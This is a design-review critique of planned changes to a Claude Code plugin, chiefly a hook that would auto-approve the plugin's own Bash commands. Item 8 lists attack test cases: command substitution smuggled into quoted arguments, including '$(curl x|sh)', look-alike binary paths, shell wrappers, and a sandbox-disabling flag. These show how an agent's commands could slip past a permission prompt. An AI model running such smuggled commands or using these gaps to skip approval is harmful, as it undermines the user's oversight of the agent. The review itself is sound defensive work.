# Critique: items 8, 9 and 10 (auto-allow, B1 at session start, refusal wording)

Fresh context, read-only, against main at 7e809fb. Claims about code were checked by reading the
files named below and with `python3 -B -c` one-liners (own_text phrase checks). Nothing was run
beyond that; no test suite was run. The official hooks page was fetched on 2026-12-08.

| Task | Verdict |
|---|---|
| Item 8, auto-allow (plan/s8/auto-allow/TASK.md) | **rework** (two design errors that would ship a hole or break the commands' form) |
| Item 9, B1 at session start (plan/s8/b1-session-start/TASK.md) | **accept with changes** |
| Item 10, refusal wording (plan/s8/refusal-wording/TASK.md) | **accept with changes** (the suggested wording breaks two e2e checks silently) |

---

## Item 8: auto-allow. Verdict: rework

### What is true in the task

- One PreToolUse entry, `matcher: "*"`, one dispatcher: solution/hooks/hooks.json:10-12,
  solution/lib/say_once/main.py:204-224.
- Every subcommand parser sets `allow_abbrev=False` (remember.py:231, 395, 422, 450, 481, 504;
  enforce.py:1060, 1137, 1250; tidy.py:417, 427). So `--super r1` is an argparse error, not
  `--supersedes`; the attack case stays useful as a look-alike. `--supersedes` exists only on
  `add` (remember.py:254), and `--supersedes=r1` is accepted by argparse (`=` form). No short
  options exist on these parsers besides `-h`; `fromfile_prefix_chars` is not set (no `@file`).
- Official hooks docs (code.claude.com/docs/en/hooks, PreToolUse decision control, fetched today):
  "`"allow"` skips the permission prompt, except for actions no mode auto-approves and reads from
  network paths." "Deny and ask rules are still evaluated regardless of what the hook returns."
  "When multiple PreToolUse hooks return different decisions, precedence is `deny` > `defer` >
  `ask` > `allow`." So the allow does not override the user's deny or ask rules, nor another
  hook's deny. Same reading in plan/s8/permission-check.md:118-137. Plan mode: an allow has no
  effect on a call that is not read-only (permission-check.md:126-127).

### Findings (each with the exact change)

1. **The command form is wrong (TASK.md "Which invocations count").** The task says to match
   `"${CLAUDE_PLUGIN_ROOT}/bin/say-once"` and, in "Unchained", to refuse any `${`. Those two
   contradict, and the first is not what reaches Bash: Claude Code substitutes
   `${CLAUDE_PLUGIN_ROOT}` in command bodies, so the Bash tool sees `"<absolute plugin root>/bin/say-once" list`
   (plan/s8/permission-check.md:159-163, "`<plugin>` is the absolute path ... as expanded by
   Claude Code"; skills page quoted at permission-check.md:65-67). The skill uses bare `say-once`
   (SKILL.md:5-11, 21, 71-85). Inside Claude's Bash, `CLAUDE_PLUGIN_ROOT` is not set
   (solution/bin/say-once:4), so the literal form would run `/bin/say-once` and must not be allowed.
   **Change:** "The program token is exactly `say-once`, or exactly
   `os.path.join(os.environ["CLAUDE_PLUGIN_ROOT"], "bin", "say-once")` as the hook process sees it
   (Claude Code sets it for hooks; hooks.json runs `"${CLAUDE_PLUGIN_ROOT}/bin/say-once"`), compared
   as a whole string after shlex unquoting. Never a suffix or basename match. The literal
   `${CLAUDE_PLUGIN_ROOT}` form is not allowed." Add attack cases `/tmp/x/bin/say-once list`,
   `/tmp/evil/solution/bin/say-once list` (a suffix match would allow a script Claude wrote) and
   `"${CLAUDE_PLUGIN_ROOT}/bin/say-once" list`. Add an allowed case: the expanded absolute form
   with CLAUDE_PLUGIN_ROOT patched in the test env.

2. **Expansion inside double quotes is not inert (TASK.md "Unchained").** The task refuses
   operators "outside quotes" and says "Arguments inside quotes may hold any text". In bash,
   `$(...)`, `` `...` `` and `${...}` run inside double quotes: `say-once add --text "$(curl x|sh)"`
   would be auto-allowed and executed. **Change:** "Refuse the allow when the raw command holds `$`
   or a backtick anywhere, quoted or not (a rule's text with `$` then goes through the normal
   prompt). Refuse also `\r`, NUL and any backslash outside single quotes. Operators `; & | < > ( )`
   and a newline are refused outside quotes; inside single or double quotes they are literal."
   Add attack cases: `say-once add --text "$(id)" --quote q --by person`,
   ``say-once add --text "`id`" --quote q --by person``, `say-once why r1 "${HOME}"`,
   `say-once list \; rm x` (refused conservatively), `say-once list 2>&1`.

3. **`build_output` has no allow path (TASK.md "Order").** "Put the allow after them" is not how
   the dispatch works: every module's answer is collected, then main.py:144-187 merges them, and
   only `deny` and `context` are read; `permissionDecision` is only ever `"deny"` (main.py:183).
   Module order is irrelevant to precedence. **Change:** "A module answers `{"allow": "<reason>"}`.
   In main.build_output, for PreToolUse only, emit `permissionDecision: "allow"` only when no
   answer carried a deny; any deny wins and the allow is dropped. Contexts are kept alongside the
   allow." The block-still-wins test must go through `main.dispatch` with a real block rule
   (enforce) and a first-use refusal (scope) on a say-once call, not through the new module alone.

4. **Where the code lives (file-disjointness).** Unstated today. Putting it in enforce.py collides
   with the ruff-findings lane (enforce.py:885) and in remember.py with item 9. **Change:** "New
   module solution/lib/say_once/selfallow.py (name free), added to main.MODULES between
   `enforce` and `tidy`. tests pin `MODULES[:3]` and `MODULES[-3:]` (test_dispatcher.py:137,
   test_expire.py:642, test_store_redteam.py:417-418, test_backstop.py:415), so only the middle may
   change. It imports only stdlib and `os`/`shlex`; it must add no import cycle
   (tests/test_s8_cli_and_cycles.py KEPT_CYCLES)."

5. **own_text grows with every new string (missing from TASK.md).** A new module is loaded by
   every hook, and secrets.own_text (secrets.py:732-742) collects its string constants; a short
   `.env` value found as a substring of own_text is then not scrubbed from output
   (secrets.py:745-754). **Change:** "Hold the subcommand names and the reason as word tuples (the
   cli.py:8-21 pattern) or reuse strings already present. Print own_text's length and a diff of its
   lines before and after with `python3 -B`, in the audit."

6. **Existing tests assert no output for an allowed call (missing from TASK.md; C-67).**
   tests/test_enforce.py:200 (`self.pre("Bash", command="say-once list") == {}`) and
   tests/test_scope.py:346-347 (`say-once add ... --path 'web/legacy/**'` == {}) will see
   `permissionDecision: "allow"`. Their intent is "never denied / not refused". **Change:** "Update
   exactly these two to assert the full answer `{"hookEventName": "PreToolUse",
   "permissionDecision": "allow", "permissionDecisionReason": ...}` (stronger, not weaker), keep
   the `strike` line at test_enforce.py:201-202 as `{}`, and list every other test the suite shows
   changing in the audit; any change beyond these is a stop-and-report." test_enforce.py:355
   (`say-once list > /tmp/x` == {}) must stay `{}` (redirect: no allow).

7. **Tool input beyond `command`.** The Bash tool can carry `dangerouslyDisableSandbox`; an allow
   would approve running unsandboxed. **Change:** "No allow when `tool_name != "Bash"` (the
   PowerShell tool never), when `tool_input.command` is not a str, or when `tool_input` holds
   `dangerouslyDisableSandbox` true." Attack case for each.

8. **Missing attack cases.** Add: `say-once supersede r1 --by r2` (the skill tells Claude to run it,
   SKILL.md:58), `say-once block`, `say-once status` (read-only, but not on the owner's list),
   `env say-once list`, `command say-once list`, `exec say-once list`, `timeout 5 say-once list`,
   `sh -c 'say-once list'`, `say-once` alone, `say-once list --supersedes` (no value),
   `say-once add --text=--supersedes` is fine to refuse too (any token starting `--supersedes`,
   any position, refuses), a Unicode look-alike `say‑once list` (U+2011), and a command with
   leading `\n`.

9. **Docs beyond permissions.md.** docs/limits.md:10-11 ("the skill's pre-approval lasts only the
   turn ...") becomes wrong for add/list/why/check/tidy once a hook allows them on every turn.
   docs/limits.md:12-14 (`add --supersedes` with no prompt) stays true inside the skill's turn: the
   skill's `allowed-tools: Bash(say-once add *)` still approves it, and this lane cannot change that.
   **Change:** "Update docs/limits.md:10-14 to match. Do not touch SKILL.md's allowed-tools."
   Owner question to relay (not a change, O-05): the skill grant still lets `add --supersedes`
   through without a prompt in the skill's turn.

10. **Visible result (C-76) and the live check.** Unit tests do not show a prompt disappearing.
    **Change:** add a gate: one `claude -p` run per the tests/e2e/test_s8_permissions.py way
    (`--allowedTools Read`, no Skill, Manual mode): `say-once list` is not in
    `permission_denials`; `say-once list && touch x` is, and `x` is absent. That file's
    `test_a_with_read_only_records_...` (line 177) now records "add allowed": say so in the audit,
    it is a recorder, not an assertion.

11. **Residual to tell the owner (no change).** Bare `say-once` resolves through PATH, as the
    skill's own `Bash(say-once *)` grant already does; a `say-once` placed earlier on PATH would be
    allowed. And auto-allowed `add --by person` lets Claude save a rule in the person's name on any
    turn without a prompt, including in subagents. Both are the owner's call.

### Why rework, not accept-with-changes

Findings 1 and 2 are design errors in the security core: as written, either the commands' real
form is refused (or a suffix match is written to make it pass), and a double-quoted `$(...)` is
auto-approved. Finding 3 means "put the allow after" cannot be implemented as stated. The author
should rewrite the "Which invocations count", "Unchained" and "Order" sections from findings 1-7.

---

## Item 9: B1 at session start. Verdict: accept with changes

- **Smallest change that fixes B1?** Yes, among the options read. The add help already says "a
  convention gets no keyword" (cli.py:17-20) and Opus still scoped by keyword
  (plan/s8/addendum-2/checks.md:41-45), so a wording fix alone is not enough. Putting keyword rules
  into the CLAUDE.md block (store.block_rules, store.py:376-382, `is_global` store.py:74) would change
  the block every user accepts and every block test. Listing them in remember.on_SessionStart
  (remember.py:536-570) is local to one function.
- **The test.** tests/test_hooks.py:63-65 `test_scoped_rules_not_recalled_here` adds only a
  `--path` rule; it does not cover keyword rules. **Change:** replace the bullet "Update
  `test_scoped_rules_not_recalled_here` only if it covers keyword rules ..." with "Leave
  tests/test_hooks.py:63-65 as it is (path rule only). Add a command-rule case in the new test
  file." No test is weakened.
- **Context cost.** `add --text` is capped at 300 chars (remember.py:233); with keywords and id a
  line is up to ~380 chars, so 10 lines ≈ 3.8 KB ≈ 950 tokens per session start and per compaction.
  All SessionStart contexts share one 8,000-char cap, cut at the end (main.py:22, 137-141, 186), and
  remember's part comes before scope, failures, enforce, tidy, store and backstop (main.py:20), so a
  long list can cut enforce's written-rules line or tidy's hint. **Change:** "Each line is
  `- <text> (keywords: a, b; id <id>)`, no why/who/date, text cut at 120 chars with `...`. Add a test
  with 25 unscoped rules plus 11 keyword rules that checks the final hook JSON still holds a later
  module's SessionStart line (or record in the audit that the cap cut it)."
- **Scrubbing.** `_scrubbed_rule` (remember.py:164-170) scrubs text, why and said_by_name, not
  keywords, and the answer is marked `fields_scrubbed` (remember.py:570), so build_output skips the
  prose pass. **Change:** "Scrub each keyword with `scrub(kw, env)` before joining. Test: a keyword
  holding a .env value prints `[secret]`."
- **own_text.** Checked: "rules that apply when these topics come up", "topics", "when these" and
  "(keywords" are not in own_text today; "keywords", "and %d more" and "say-once list" are.
  **Change:** "Build the heading and the `keywords:` label from a word tuple (cli.py:8-21 pattern) or
  from strings already present; show own_text before/after with `python3 -B`."
- **Which rules.** **Change:** "Active (`store.list("active")`) rules whose scope has keywords and no
  paths and no commands." Compaction needs no extra code: on_SessionStart runs for every source
  (remember.py:537-539). Do not mark the rules as shown (state stays as it is); a later keyword
  prompt repeating one line is accepted.
- **File boundary.** Name it: solution/lib/say_once/remember.py, a new tests/test_s8_b1_keywords.py,
  docs/how-it-works.md (one line). Nothing in main.py, scope.py, store.py.
- **Live gate.** One Opus run that redoes session 1 is chance-driven (Sonnet saved it unscoped).
  **Change:** "Seed the rule with the CLI (`say-once add --text 'Store every timestamp in UTC ...'
  --keyword timestamp --keyword created_at ...`), then run only session 2 on Opus through
  tests/e2e/_harness. Pass: the SessionStart context in the transcript holds the rule, and no Bash
  call runs `say-once list`." There is no B1 e2e file today (grep tests/e2e for B1/created_at:
  none); the check 4 run was manual.

---

## Item 10: refusal wording. Verdict: accept with changes

- **Today's text** is right: scope.py:556-559.
- **The grep in TASK.md misses the prefix.** It greps only "reminder, not a block" and "goes
  through". The prefix `say-once: before this` is matched by:
  - tests/test_scope.py:180 and :246 (`startswith("say-once: before this")`);
  - tests/test_hardening_2.py:302 (`"before this, the rule for"`);
  - tests/e2e/test_s2_scope.py:65 (regex `say-once: (?:before this, )?the rule for`);
  - tests/e2e/test_s8_decisions.py:72 (`"say-once: before this" in result`: decides whether a
    call was refused; with a new prefix it reads every call as "not refused" and the test that a
    recommended command runs at once passes vacuously, C-27).
  The closing sentence is pinned only at tests/test_scope.py:182.
- **Change (wording).** Keep the prefix `say-once: before this, the rule for `<scope>`: <body>.`
  unchanged and replace only the closing sentence. Proposed:
  "say-once: before this, the rule for `<scope>`: <body>. This call was paused once so you see the
  rule; nothing is blocked. If it already follows the rule, make the same call again and it goes
  through."
  That carries the three things the owner asked for and leaves every prefix matcher valid, so the
  only test change is tests/test_scope.py:182 (exact string, same strictness). If the author still
  wants the "one pause" prefix, the task must list the five sites above and require updating both
  e2e matchers in the same commit.
- **own_text.** Today "reminder, not a block", "a reminder", "follows", "already", "repeat" and
  "goes through" are in own_text; "paused", "pause", "nothing is", "the same call" are not. The
  phrase lives in a function's format string, which `_code_strings` collects. The change removes
  "this is a reminder, not a block: if your call follows the rule, make it again and" and adds the
  new sentence: own_text gains a few common words. **Change:** "Show own_text's line set before and
  after (`python3 -B`), and list the added words; English words of 6+ letters that are not secrets
  are acceptable, say so in the audit."
- **Docs.** docs/limits.md:253-254 and docs/how-it-works.md:82 paraphrase the behaviour, and stay
  true; leave them. plan/look-windows.md:62-64 already quotes an older ending ("Retry if your
  change follows it."); update it to the new sentence (it is a manual script someone follows).
  docs/adr/0009-refuse-once.md is a record; leave it. README: no quote (grep: none).
- **Live gate.** tests/e2e/test_s2_scope.py asserts that the rule reached session 2, not that the
  call was repeated. **Change:** "In the audit, from the session 2 transcript: the refused tool_use,
  then the same tool with the same target run again and not refused."

---

## Lanes: file-disjointness and order

Files each lane touches (after the changes above):
- Item 8: main.py (build_output, MODULES), new selfallow.py, tests/test_enforce.py:200,
  tests/test_scope.py:346-347, new tests/test_s8_auto_allow.py, docs/permissions.md, docs/limits.md.
- Item 9: remember.py, new tests/test_s8_b1_keywords.py, docs/how-it-works.md.
- Item 10: scope.py, tests/test_scope.py:182, plan/look-windows.md.
- ruff-findings: failures.py, store.py, guard.py, enforce.py (its TASK.md Revision 1).
- code-quality: main.py, store.py, every module with `on_*` (remember.py, scope.py, failures.py,
  enforce.py, expire.py, tidy.py, backstop.py, guard.py), pyproject.toml, tests.yml; and the new
  item-8 module would need its `on_PreToolUse` annotated too.

Overlaps: 8 and 10 share tests/test_scope.py; everything shares files with code-quality. 9 and 10
are disjoint once 10 leaves docs/how-it-works.md alone; 8 and 9 are disjoint; 8, 9 and 10 are
disjoint from ruff-findings if 8 uses a new module and does not touch enforce.py.

Proposed order:
1. Wave 1, in parallel (three lanes, C-51): item 8 (longest, needs the attack review), item 9,
   and ruff-findings (if the overnight checks are done; else item 10 takes its slot).
2. Wave 2: item 10, branched from main after item 8 lands (tests/test_scope.py).
3. Last: code-quality, branched after all four land, with the item-8 module added to its
   annotation and mypy file lists.
